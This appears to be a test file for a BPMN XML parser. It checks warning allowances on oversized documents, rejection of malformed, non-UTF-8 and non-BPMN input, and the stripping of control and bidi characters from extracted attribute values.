      "BPMN could not be parsed: Cannot read properties of undefined (reading 'handleEnd')",
    );
  }, 120_000);

  // Past the allowance the handlers read nothing more, which never makes a
  // parse fail: where it fails anyway, the parse error is the document's
  // own and the answer stays `not-xml`, as without the allowance.
  it.each<[string, string]>([
    ['a truncated document', ''],
    ['a wrong end tag', '</bpmn:task></bpmn:definitions>'],
  ])('refuses %s with too many element warnings as not-xml', async (_name, end) => {
    const xml = `<bpmn:definitions xmlns:bpmn="${BPMN_NS}" id="D"><bpmn:process id="P">${'\n'.repeat(300_000)}${'<bpmn:foo/>'.repeat(200)}${end}`;
    expect(locateAllowance(xml)).toBeLessThan(200);
    const err = await expectRejected(xml, 'not-xml');
    expect(err.message).toMatch(/^BPMN could not be parsed: unparsable content /);
    expect(err.message).toMatch(end === '' ? /unexpected end of file$/ : /closing tag mismatch$/);
  });

  it('locates at most the allowance of element warnings, then reads on without them', async () => {
    // five unknown elements, two texts in a process, one duplicate id
    const xml = model(
      'c7',
      `${'<bpmn:foo/>'.repeat(5)}x<!---->y<bpmn:task id="T" /><bpmn:task id="T" />`,
    );
    expect(located((await plain.fromXML(xml)).warnings)).toBe(8);
    for (const allowance of [0, 1, 7, 8, 20]) {
      const warnings = new ElementWarnings(allowance);
      const result = await parseBpmn(xml, 'camunda', warnings);
      expect(located(result.warnings), `allowance ${allowance}`).toBe(Math.min(allowance, 8));
      expect(warnings.exceeded).toBe(allowance < 8);
      expect(warnings.count).toBe(Math.min(allowance + 1, 8));
      expect(warnings.first).toBe('unknown type <bpmn:Foo>');
    }
  });

  it('shares the allowance with the markup warnings and parses up to it as before', async () => {
    // line feeds keep the allowance small: each warning costs a match of all of them
    const doc = (markup: number, unknown: number) =>
      model(
        'c7',
        `${'\n'.repeat(1_600_000)}<bpmn:callActivity id="Call_1" calledElement="billing" ${'a="x" '.repeat(markup + 1)}/>${'<bpmn:foo/>'.repeat(unknown)}`,
      );
    const allowance = locateAllowance(doc(0, 0));
    expect(allowance).toBe(10);
    expect(locateAllowance(doc(allowance + 1, allowance + 1))).toBe(allowance);
    const clean = await extract(doc(0, 0));

    const full = await extract(doc(3, allowance - 3));
    expect(full.facts).toEqual(clean.facts);
    expect(full.warnings).toHaveLength(clean.warnings.length + allowance);
    expect(full.warnings.filter((w) => w.message.includes('already defined'))).toHaveLength(3);
    const onlyMarkup = await extract(doc(allowance, 0));
    expect(onlyMarkup.facts).toEqual(clean.facts);
    expect(onlyMarkup.warnings).toHaveLength(clean.warnings.length + allowance);

    const tooMany = await expectRejected(doc(3, allowance - 2), 'not-bpmn');
    expect(tooMany.message).toContain(
      `more than ${allowance - 3} elements, texts or ids bpmn-moddle cannot read (as many as it may locate in a document of this size and line count, after 3 malformed attributes or texts outside the root element)`,
    );
    const markup = await expectRejected(doc(allowance + 1, 0), 'not-xml');
    expect(markup.message).toContain(`more than ${allowance} malformed attributes`);
  }, 60_000);

  it('reads every corpus model and malformed documents as bpmn-moddle alone does', async () => {
    const settle = async (parsing: Promise<ParseResult>) => {
      try {
        const { rootElement, elementsById, warnings } = await parsing;
        return {
          root: JSON.stringify(rootElement, (key, value: unknown) =>
            key === '$parent' ? undefined : value,
          ),
          ids: Object.keys(elementsById),
          warnings: warnings.map((w) => w.message),
        };
      } catch (err) {
        return { error: err instanceof Error ? err.message : String(err) };
      }
    };
    const documents = [
      model('c7', `${'<bpmn:foo/>'.repeat(3)}x<!---->y<bpmn:task id="T" /><bpmn:task id="T" />`),
      model('c7', '<bpmn:task id="1bad" /><bpmn:task id="T" a="1" a="2" />'),
      model(
        'c7',
        '<bpmn:textAnnotation id="A"><bpmn:text><b>x</b></bpmn:text></bpmn:textAnnotation>',
      ),
      model(
        'c7',
        '<bpmn:textAnnotation id="A"><bpmn:text>a<b/>b</bpmn:text></bpmn:textAnnotation>',
      ),
      model(
        'c7',
        '<bpmn:textAnnotation id="A"><bpmn:text><b><c/>x</b></bpmn:text></bpmn:textAnnotation>',
      ),
      model(
        'c7',
        '<bpmn:task id="T"><bpmn:documentation>a<b>c</b></bpmn:documentation></bpmn:task>',
      ),
      model(
        'c7',
        '<bpmn:sequenceFlow id="F" sourceRef="Q" targetRef="R"><bpmn:conditionExpression>a</bpmn:conditionExpression></bpmn:sequenceFlow>',
      ),
      `<![CDATA[c]]>${model('c7', '')}<![CDATA[d]]>`,
      `<bpmn:definitions xmlns:bpmn="${BPMN_NS}" id="D"><bpmn:process id="P"></bpmn:definitions>`,
    ];
    const corpus = fileURLToPath(new URL('../../../eval/corpus/', import.meta.url));
    for (const landscape of ['_sample', 'nordwind-handel', 'stadtwerke-auental']) {
      const dir = path.join(corpus, landscape, 'models');
      for (const entry of await readdir(dir, { recursive: true })) {
        if (entry.endsWith('.bpmn')) documents.push(await readFile(path.join(dir, entry), 'utf8'));
      }
    }
    expect(documents.length).toBeGreaterThan(60);
    for (const xml of documents) {
      const expected = await settle(plain.fromXML(xml));
      expect(await settle(parseBpmn(xml, 'camunda'))).toEqual(expected);
    }
  }, 60_000);
});

describe('parse warnings beyond MAX_WARNINGS', () => {
  afterEach(() => {
    vi.restoreAllMocks();
  });

  // A message can quote a whole start tag, and reading it copies it whole:
  // only the warnings extractFacts reports are read, the rest counted.
  it('reads the messages of the first MAX_WARNINGS only', async () => {
    // the class behind the export, whose instances moddle.ts parses with
    const prototype = Object.getPrototypeOf(new BpmnModdle()) as BpmnModdle;
    const fromXml = Reflect.get<BpmnModdle, 'fromXML'>(prototype, 'fromXML');
    let read = 0;
    vi.spyOn(prototype, 'fromXML').mockImplementation(async function (this: BpmnModdle, ...args) {
      const result = await fromXml.apply(this, args);
      const message = (i: number): ParseWarning => ({
        get message() {
          read++;
          return `warning ${i}`;
        },
      });
      return {
        ...result,
        warnings: Array.from({ length: 3 * MAX_WARNINGS }, (_, i) => message(i)),
      };
    });
    const result = await extract(model('c7', '<bpmn:task id="T" />'));
    expect(read).toBe(MAX_WARNINGS);
    expect(result.warnings).toHaveLength(MAX_WARNINGS + 1);
    expect(result.warnings[0]).toEqual({ code: 'parse-warning', message: 'warning 0' });
    expect(result.warnings.at(-1)).toEqual({
      code: 'too-many-warnings',
      message: `${2 * MAX_WARNINGS} more warnings omitted`,
    });
  });
});

describe('the reader this follows (saxen and moddle-xml)', () => {
  // markup-warnings.ts follows saxen's tokenizer, moddle.ts moddle-xml's
  // Reader; only bpmn-moddle is pinned in package.json. Another release of
  // either fails here first: check both files against it, then update.
  it('is the release installed', () => {
    const versionOf = (pkg: string, from: string) =>
      (createRequire(from)(`${pkg}/package.json`) as { version: string }).version;
    const require = createRequire(import.meta.url);
    const moddleXml = createRequire(require.resolve('bpmn-moddle')).resolve('moddle-xml');
    expect({
      saxen: versionOf('saxen', moddleXml),
      'moddle-xml': versionOf('moddle-xml', require.resolve('bpmn-moddle')),
    }).toEqual(FOLLOWED_READER);
  });

  it.each(MARKUP_CASES)(
    'gives the warnings and quotes counted for %j',
    async (xml, warnings, quoted) => {
      expect(await readerCost(xml)).toMatchObject({ warnings, quoted });
    },
  );

  it.each(NAMESPACE_CASES)(
    'copies at most the namespace entries counted for %j',
    async (xml, counted, copied) => {
      expect((await readerCost(xml)).namespaceCopies).toBe(copied);
      expect(copied).toBeLessThanOrEqual(counted);
    },
  );
});

describe('malformed input', () => {
  it.each([
    ['empty input', ''],
    ['plain text', 'garbage'],
    ['an unterminated comment', `<bpmn:definitions xmlns:bpmn="${BPMN_NS}"><!-- never closed`],
    [
      'an unterminated CDATA section',
      `<bpmn:definitions xmlns:bpmn="${BPMN_NS}"><![CDATA[ never closed`,
    ],
    ['an unterminated root tag', `<bpmn:definitions xmlns:bpmn="${BPMN_NS}"`],
    [
      'markup that cannot start a tag',
      `<bpmn:definitions xmlns:bpmn="${BPMN_NS}">< bpmn:process/></bpmn:definitions>`,
    ],
    [
      'mismatched closing tags',
      `<bpmn:definitions xmlns:bpmn="${BPMN_NS}"><bpmn:process id="P"></bpmn:definitions>`,
    ],
  ])('rejects %s as not-xml', async (_name, xml) => {
    await expectRejected(xml, 'not-xml');
  });

  it('rejects bytes that are not UTF-8', async () => {
    const latin1 = Uint8Array.from([
      ...new TextEncoder().encode(`<bpmn:definitions xmlns:bpmn="${BPMN_NS}" name="`),
      0xe4,
      0x22,
      0x2f,
      0x3e,
    ]);
    const err = await expectRejected(latin1, 'not-xml');
    expect(err.message).toContain('UTF-8');
    // the cause, structured, so a caller can name the remedy (UX-SIMPLIFICATION.md §3.9 item 5)
    expect(err.encoding).toBe('not-utf-8');
  });

  it('rejects UTF-16, naming the encoding as the cause', async () => {
    const le = await expectRejected(Uint8Array.from([0xff, 0xfe, 0x3c, 0x00]), 'not-xml');
    const be = await expectRejected(Uint8Array.from([0xfe, 0xff, 0x00, 0x3c]), 'not-xml');
    expect([le.encoding, be.encoding]).toEqual(['utf-16', 'utf-16']);
  });

  it('names no encoding where the markup is the cause', async () => {
    const err = await expectRejected(`<bpmn:definitions xmlns:bpmn="${BPMN_NS}">`, 'not-xml');
    expect(err.encoding).toBeUndefined();
  });
});

describe('not BPMN', () => {
  it.each([
    ['a foreign root element', '<foo/>'],
    ['definitions of another namespace', '<x:definitions xmlns:x="urn:other" />'],
    ['definitions without namespace', '<definitions><process id="P" /></definitions>'],
    ['a BPMN element other than definitions', `<bpmn:process xmlns:bpmn="${BPMN_NS}" id="P" />`],
  ])('rejects %s', async (_name, xml) => {
    await expectRejected(xml, 'not-bpmn');
  });
});

describe('model key', () => {
  it.each(['', 'Billing/Dunning', 'a//b', '/a', 'a/', 'a b', 'a#b'])(
    'rejects %j',
    async (modelKey) => {
      await expectRejected(model('c7', ''), 'invalid-model-key', { modelKey });
    },
  );
});

/** Control characters and bidi formatting characters (the documentation's `\n` is removed first). */
const UNSAFE = /[\p{Cc}\u061C\u200E\u200F\u202A-\u202E\u2066-\u2069]/u;

/** Every string anywhere in `value` (keys included), with its path. */
function strings(value: unknown, at = '$'): Array<[string, string]> {
  if (typeof value === 'string') return [[at, value]];
  if (Array.isArray(value)) return value.flatMap((v, i) => strings(v, `${at}[${i}]`));
  if (typeof value === 'object' && value !== null) {
    return Object.entries(value).flatMap(([k, v]) => [
      [`${at}.<key>`, k] as [string, string],
      ...strings(v, `${at}.${k}`),
    ]);
  }
  return [];
}

function expectNoUnsafeCharacters(result: ExtractResult): void {
  const unsafe = strings(result).filter(([, s]) => UNSAFE.test(s.replaceAll('\n', '')));
  expect(unsafe).toEqual([]);
}

/** NUL, a right-to-left override and SOH, as XML character references. */
const JUNK = '&#0;&#x202E;&#1;';

describe('control and bidi characters in attribute values', () => {
  it('strips them from C7 call attributes (binding, version, version tag, tenant)', async () => {
    const result = await extract(
      model(
        'c7',
        `<bpmn:callActivity id="Call_1" name="Rechnung${JUNK}" calledElement="Process_Billing${JUNK}"
           camunda:calledElementBinding="version${JUNK}" camunda:calledElementVersion="1${JUNK}2"
           camunda:calledElementVersionTag="${JUNK}" camunda:calledElementTenantId="t${JUNK}x" />`,
      ),
    );
    const call = factOf(result, 'call', 'Call_1');
    expect(call.label).toBe('Rechnung');
    expect(call.keyRaw).toBe('Process_Billing');
    expect(call.attrs).toMatchObject({ binding: 'version', version: '12', tenantId: 'tx' });
    expect(call.attrs).not.toHaveProperty('versionTag');
    expect(result.warnings).toEqual([]);
    expectNoUnsafeCharacters(result);
  });

  it('strips them from a C8 correlation key and binding type', async () => {
    const result = await extract(
      definitions(
        'c8',
        `${process(`<bpmn:receiveTask id="Receive_1" messageRef="Message_1" />
           <bpmn:callActivity id="Call_1"><bpmn:extensionElements>
             <zeebe:calledElement processId="billing${JUNK}" bindingType="deployment${JUNK}" versionTag="v1${JUNK}" />
           </bpmn:extensionElements></bpmn:callActivity>`)}
         <bpmn:message id="Message_1" name="Zahlung${JUNK}"><bpmn:extensionElements>
           <zeebe:subscription correlationKey="=order${JUNK}.id" />
         </bpmn:extensionElements></bpmn:message>`,
      ),
    );
    expect(factOf(result, 'msg_catch', 'Receive_1').attrs).toMatchObject({
      messageName: 'Zahlung',
      correlationKey: '=order.id',
    });
    expect(factOf(result, 'call', 'Call_1')).toMatchObject({
      keyRaw: 'billing',
      attrs: { binding: 'deployment', versionTag: 'v1' },
    });
    expectNoUnsafeCharacters(result);
  });

  it('treats a name of nothing but control characters as missing', async () => {
    const result = await extract(
      model(
        'c7',
        `<bpmn:intermediateThrowEvent id="Throw_1" name="Zahlung eingegangen">
           <bpmn:messageEventDefinition messageRef="Message_1" />
         </bpmn:intermediateThrowEvent>`,
        `<bpmn:message id="Message_1" name="${JUNK}" />`,
      ),
    );
    const fact = factOf(result, 'msg_throw', 'Throw_1');
    expect(fact.keyRaw).toBe('Zahlung eingegangen');
    expect(fact.attrs).not.toHaveProperty('messageName');
  });

  const CORPUS_DIR = fileURLToPath(new URL('../../../eval/corpus/', import.meta.url));
  /** Free-text attributes that end up in labels, keys or attrs. */
  const TEXT_ATTRIBUTE =
    /(\s(?:name|calledElement|camunda:calledElement\w*|processId|bindingType|versionTag|correlationKey)=")([^"]*)"/g;

  it('extracts every corpus model with junk in every text attribute exactly like the clean model', async () => {
    const files: string[] = [];
    for (const landscape of ['_sample', 'nordwind-handel', 'stadtwerke-auental']) {
      const dir = path.join(CORPUS_DIR, landscape, 'models');
      for (const entry of await readdir(dir, { recursive: true })) {
        if (entry.endsWith('.bpmn')) files.push(path.join(dir, entry));
      }
    }
    expect(files.length).toBeGreaterThan(50);
    for (const file of files) {
      const xml = await readFile(file, 'utf8');
      const dirty = xml.replace(TEXT_ATTRIBUTE, `$1$2${JUNK}"`);
      expect(dirty, file).not.toBe(xml);
      const clean = await extractFacts(xml, { modelKey: MODEL_KEY });
      const result = await extractFacts(dirty, { modelKey: MODEL_KEY });
      expectNoUnsafeCharacters(result);
      expect(result.facts, file).toEqual(clean.facts);
      expect(result.processes, file).toEqual(clean.processes);
      expect(result.messageFlows, file).toEqual(clean.messageFlows);
    }
  });
});
